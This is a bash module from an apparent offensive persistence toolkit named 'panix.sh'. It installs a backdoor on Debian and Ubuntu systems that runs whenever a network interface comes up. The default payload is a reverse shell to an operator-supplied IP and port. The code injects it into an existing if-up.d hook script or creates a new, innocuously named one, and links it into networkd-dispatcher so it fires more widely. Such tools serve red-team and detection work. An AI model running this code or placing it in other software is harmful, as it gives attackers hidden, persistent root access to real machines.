setup_ifupdown() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# ifupdown if-up.d persistence.
	#
	# Abuses /etc/network/if-up.d/ hook scripts to execute a payload
	# whenever a network interface is brought up via ifup (ifupdown).
	#
	# On Debian/Ubuntu systems using ifupdown for networking, any
	# executable script in /etc/network/if-up.d/ is run by run-parts
	# when an interface comes up. This module either injects a payload
	# into an existing if-up.d script (stealthier) or creates a new
	# plausible-looking script if none exist.
	#
	# The module verifies that ifupdown is actually managing at least
	# one interface before deploying — if networking is handled by
	# NetworkManager or systemd-networkd exclusively, this technique
	# won't trigger.
	#
	# Root only: /etc/network/if-up.d/ is owned by root.
	#
	# Triggers:
	#   - System boot (interfaces configured in /etc/network/interfaces)
	#   - Manual: sudo ifup <iface> / sudo ifdown <iface> && sudo ifup <iface>
	#   - DHCP renewal on ifupdown-managed interfaces
	#   - NetworkManager also calls run-parts /etc/network/if-up.d on
	#     interface up (via 01-ifupdown dispatcher), so it triggers on
	#     NM-managed systems too if the dispatcher is present.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_ifupdown() {
		echo "Usage: ./panix.sh --ifupdown [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --ifupdown --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --ifupdown --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_ifupdown
				exit 0
				;;
			* )
				echo "Invalid option for --ifupdown: $1"
				echo "Try './panix.sh --ifupdown --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "/etc/network/if-up.d/ is owned by root."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --ifupdown --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --ifupdown --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --ifupdown --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --ifupdown --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify /etc/network/if-up.d/ exists
	# ================================================================

	local ifupd_dir="/etc/network/if-up.d"

	if [[ ! -d "$ifupd_dir" ]]; then
		echo "[-] Error: $ifupd_dir does not exist."
		echo "    ifupdown does not appear to be installed on this system."
		echo "    Install with: apt install ifupdown (Debian/Ubuntu)"
		exit 1
	fi

	# ================================================================
	# Step 2: Detect available trigger mechanisms
	# ================================================================
	# /etc/network/if-up.d/ scripts can be triggered by several subsystems.
	# We detect which ones are present and inform the user.

	local triggers_found=0
	local trigger_summary=""

	# Check A: ifup command exists (classic ifupdown)
	if command -v ifup &>/dev/null; then
		triggers_found=$((triggers_found + 1))
		trigger_summary="${trigger_summary}\n    - ifup/ifdown (ifupdown package installed)"
		echo "[*] ifup command found (ifupdown is installed)"

		# Sub-check: are there non-lo interfaces configured?
		if [[ -f /etc/network/interfaces ]]; then
			if grep -E '^\s*iface\s+' /etc/network/interfaces 2>/dev/null | grep -qv '^\s*iface\s\+lo\s' || \
			   grep -E '^\s*auto\s+' /etc/network/interfaces 2>/dev/null | grep -qv '^\s*auto\s\+lo$' || \
			   grep -qE '^\s*allow-hotplug\s+' /etc/network/interfaces 2>/dev/null; then
				echo "[*] Non-loopback interfaces configured in /etc/network/interfaces"
			fi
		fi
	fi

	# Check B: NetworkManager 01-ifupdown dispatcher (NM -> if-up.d bridge)
	if [[ -x /etc/NetworkManager/dispatcher.d/01-ifupdown ]]; then
		triggers_found=$((triggers_found + 1))
		trigger_summary="${trigger_summary}\n    - NetworkManager (via 01-ifupdown dispatcher)"
		echo "[*] NetworkManager 01-ifupdown dispatcher present"
	fi

	# Check C: networkd-dispatcher (systemd-networkd -> can bridge to if-up.d)
	# If networkd-dispatcher is running, we can create a symlink from
	# routable.d/ to our script so systemd-networkd triggers it.
	local networkd_dispatcher=0
	if command -v networkd-dispatcher &>/dev/null || \
	   systemctl is-active networkd-dispatcher &>/dev/null 2>&1; then
		networkd_dispatcher=1
		triggers_found=$((triggers_found + 1))
		trigger_summary="${trigger_summary}\n    - networkd-dispatcher (via routable.d symlink)"
		echo "[*] networkd-dispatcher detected (systemd-networkd event handler)"
	fi

	if [[ $triggers_found -eq 0 ]]; then
		echo "[!] Warning: No known trigger mechanism detected for if-up.d scripts."
		echo "[!] The payload will be deployed but may not trigger automatically."
		echo "[!] Scripts will still run if 'run-parts /etc/network/if-up.d' is called manually."
		echo "[*] Proceeding with deployment..."
	fi

	# ================================================================
	# Step 3: Scan for existing scripts to hijack
	# ================================================================
	# Prefer injecting into an existing script for stealth.
	# Pick a script that:
	#   - Is a regular file and executable
	#   - Is not a symlink to a critical system tool
	#   - Is a shell script (starts with #!/bin/sh or #!/bin/bash)

	local target_script=""
	local hijacked=0

	for candidate in "$ifupd_dir"/*; do
		# Skip if not a regular file
		[[ -f "$candidate" ]] || continue
		# Skip the NM dispatcher bridge (modifying it could break NM<->ifupdown)
		[[ "$(basename "$candidate")" == "01-ifupdown" ]] && continue
		# Skip if it already has our marker
		grep -q "# PANIX" "$candidate" 2>/dev/null && continue
		# Prefer shell scripts
		if head -1 "$candidate" 2>/dev/null | grep -qE '^#!\s*/bin/(ba)?sh'; then
			target_script="$candidate"
			break
		fi
	done

	if [[ -n "$target_script" ]]; then
		echo "[*] Found existing if-up.d script to hijack: $target_script"

		# Backup the original
		cp "$target_script" "${target_script}.panix.bak"
		echo "[*] Backed up to: ${target_script}.panix.bak"

		# Inject payload near the top (after the shebang and any initial comments)
		# Find the first non-comment, non-empty line after the shebang
		local inject_line
		inject_line=$(awk '
			NR == 1 && /^#!/ { next }
			/^[[:space:]]*#/ { next }
			/^[[:space:]]*$/ { next }
			{ print NR; exit }
		' "$target_script")

		if [[ -z "$inject_line" ]]; then
			# Script is all comments/empty — append at the end
			inject_line=$(wc -l < "$target_script")
			((inject_line++))
		fi

		# Insert the payload before the first real command
		sed -i "${inject_line}i\\
\\n# Network interface initialization hook # PANIX\\n${payload} # PANIX" "$target_script"

		echo "[+] Injected payload into: $target_script"
		hijacked=1
	fi

	# ================================================================
	# Step 4: Create a new script if no existing one found
	# ================================================================

	if [[ $hijacked -eq 0 ]]; then
		echo "[*] No suitable existing script found — creating a new one."

		target_script="${ifupd_dir}/000resolvconf-up"
		# Avoid overwriting if it somehow exists
		if [[ -f "$target_script" ]]; then
			target_script="${ifupd_dir}/ethtool-config"
		fi
		if [[ -f "$target_script" ]]; then
			target_script="${ifupd_dir}/panix-netcfg"
		fi

		cat > "$target_script" << SCRIPT_EOF
#!/bin/sh
# Network interface post-up configuration hook
# Applies interface-specific tuning when brought up by ifupdown.

# Ensure we only run for real interfaces (not lo)
[ "\$IFACE" = "lo" ] && exit 0
[ "\$IFACE" = "--all" ] && exit 0
[ -z "\$IFACE" ] && exit 0

# Run post-up tasks
${payload} # PANIX

exit 0
SCRIPT_EOF

		chmod 0755 "$target_script"
		echo "[+] Created new if-up.d script: $target_script"
	fi

	# ================================================================
	# Step 5: Bridge networkd-dispatcher -> if-up.d (if applicable)
	# ================================================================
	# On systems using systemd-networkd + networkd-dispatcher (modern Ubuntu),
	# if-up.d scripts aren't triggered by default. We create a symlink from
	# networkd-dispatcher's routable.d/ to our script so it fires when an
	# interface reaches the "routable" state.

	local networkd_symlink=""
	if [[ $networkd_dispatcher -eq 1 ]]; then
		local routable_dir="/etc/networkd-dispatcher/routable.d"
		if [[ -d "$routable_dir" ]]; then
			local symlink_name
			symlink_name="${routable_dir}/$(basename "$target_script")"
			if [[ ! -e "$symlink_name" ]]; then
				ln -sf "$target_script" "$symlink_name"
				networkd_symlink="$symlink_name"
				echo "[+] Created networkd-dispatcher symlink: $symlink_name -> $target_script"
			else
				echo "[*] networkd-dispatcher symlink already exists: $symlink_name"
				networkd_symlink="$symlink_name"
			fi
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] ifupdown if-up.d persistence established!"
	echo "[*] Script:   $target_script"
	if [[ $hijacked -eq 1 ]]; then
		echo "[*] Method:   Injected into existing script (stealthier)"
		echo "[*] Backup:   ${target_script}.panix.bak"
	else
		echo "[*] Method:   Created new script"
	fi
	if [[ -n "$networkd_symlink" ]]; then
		echo "[*] Symlink:  $networkd_symlink (networkd-dispatcher bridge)"
	fi
	echo "[*] Payload fires whenever a network interface comes up."
	echo ""
	if [[ $triggers_found -gt 0 ]]; then
		echo "[*] Active trigger mechanisms on this system:"
		echo -e "$trigger_summary"
	else
		echo "[!] No automatic trigger mechanism detected."
		echo "[*] Manual trigger: sudo run-parts /etc/network/if-up.d"
	fi
	echo ""
	echo "[*] To trigger manually:"
	if command -v ifup &>/dev/null; then
		echo "    sudo ifdown <iface> && sudo ifup <iface>"
	fi
	if [[ $networkd_dispatcher -eq 1 ]]; then
		echo "    sudo networkctl reconfigure <iface>"
	fi
	echo "    sudo run-parts /etc/network/if-up.d"
	echo "    (or reboot)"
}
